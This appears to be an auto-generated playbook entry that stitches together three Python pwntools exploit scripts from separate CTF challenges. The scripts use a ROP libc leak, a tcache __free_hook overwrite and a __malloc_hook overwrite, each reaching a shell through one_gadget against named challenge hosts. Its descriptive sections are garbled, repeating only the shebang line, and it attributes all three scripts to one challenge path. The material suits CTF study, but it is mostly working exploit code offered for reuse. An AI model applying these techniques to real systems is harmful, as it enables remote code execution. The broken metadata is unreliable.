# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D81B431CD700E261`
> Repository: nobodyisnobody/write-ups
> Original path: 404CTF.2022/pwn/Patchwork/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2022/pwn/Patchwork/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 404 CTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]

exe = ELF('./recrutement_patched')
libc = ELF('./libc.so.6')

host, port = "challenge.404ctf.fr", "30690"

p = remote(host,port)

p.sendlineafter(':', 'scientifique')

bss = 0x00000000601c00

pop_rdi = 0x0000000000400763 # pop rdi ; ret
payload = 'A'*0x40+p64(bss)
payload += p64(pop_rdi)+p64(exe.got['puts'])+p64(0x4006c2)

p.sendlineafter(':' , payload)

p.recvuntil('peu.\n', drop=True)
libc.address = u64(p.recvuntil('\n',drop=True).ljust(8,'\x00')) - libc.sym['puts']
print('libc base = '+hex(libc.address))

onegadgets = one_gadget('libc.so.6', libc.address)

payload2 = 'sh'.ljust(0x48,'\x00')
payload2 += p64(onegadgets[0])
p.sendline(payload2)

p.sendline('cat flag.txt')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

exe = ELF('./ductfnote')
libc = ELF('./libc.so.6')

host, port = "pwn-2021.duc.tf","31917"

if args.LOCAL:
  p = process(exe.path)
else:
  p = remote(host,port)

def add(size):
  p.sendlineafter('>> ','1')
  p.sendlineafter('Size: ', str(size))

def edit(data):
  p.sendlineafter('>> ','3')
  p.sendline(data)

def delete():
  p.sendlineafter('>> ','4')

def show():
  p.sendlineafter('>> ','2')

# expand length
add(0x7f)
edit(b'A'*212+p64(0x21)+p32(0xffffffff)+p32(0)+p64(0)*2+p64(0x391))
delete()

add(0x3a0)
delete()

add(0x80)
delete()

add(0x300)
show()
buff = p.recvuntil('', drop=True)

heap = u64(buff[0x138:0x140])
print('heap = '+hex(heap))

edit(b'A'*128+b'\x00'*20+p64(heap)+p64(heap+0x2b0)+p64(heap+0x2b0)+b'\x00'*40 +p64(0x21)+p32(0xffffffff)+p32(0)+p64(0)*2+p64(0x3b1))

add(0x3a0)
edit(b'\x07\x00'*63)

delete()
add(0x80)
show()
buff = p.recvuntil('', drop=True)
leak_libc = u64(buff[0x28:0x30])
print('leak libc = '+hex(leak_libc))
libc.address = leak_libc - 0x1ebe60
print('libc base = '+hex(libc.address))

edit(b'bbbb'+p64(libc.symbols['__free_hook']-8)*15)
add(0x80)
edit(b'bbbb'+p64(libc.symbols['__free_hook']-8)*15)

onegadgets = one_gadget('libc.so.6', libc.address)
add(0x90)
edit(b'cccc'+p64(onegadgets[1]))

delete()

p.sendline('id; cat flag*')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

exe = ELF('./chall.patched')
libc = ELF('./libc.so.6')

host, port = "host.cg21.metaproblems.com", "3150"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

'''
1. String
2. Integer
3. Long Long
4. Character
'''
def createS(size,data):
  p.sendlineafter('Exit\n', '1')
  p.sendlineafter('Character\n', '1')
  p.sendlineafter('to be\n', str(size))
  p.sendlineafter('data\n', data)

def createL(val):
  p.sendlineafter('Exit\n', '1')
  p.sendlineafter('Character\n', '3')
  p.sendlineafter('value:\n', str(val))

def editL(idx,data):
  p.sendlineafter('Exit\n', '3')
  p.sendlineafter(' modify?\n', str(idx))
  p.sendlineafter('Character\n', '3')
  p.sendlineafter('value:\n', data)

def editS(idx,size,data):
  p.sendlineafter('Exit\n', '3')
  p.sendlineafter(' modify?\n', str(idx))
  p.sendlineafter('Character\n', '1')
  p.sendlineafter('to be\n', str(size))
  p.sendlineafter('data\n', data)

def display():
  p.sendlineafter('Exit\n', '2')

createS(140000, 'A')
editL(0,'-')
display()
leak = int(p.recvuntil('\n',drop=True),10)
libc.address = leak + 0x22ff0
print('libc base = '+hex(libc.address))
onegadgets = one_gadget('libc.so.6', libc.address)

editL(0, str(libc.symbols['__malloc_hook']))
editS(0,10, p64(onegadgets[1]))

p.sendlineafter('Exit\n', '3')
p.sendlineafter(' modify?\n', '0')
p.sendlineafter('Character\n', '1')
p.sendlineafter('to be\n', '150000')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `404CTF.2022/pwn/Patchwork/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2022/pwn/Patchwork/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DownUnderCTF.2021/pwn/DUCTFnote/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MetaCtf.2021/pwn/Unionized/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
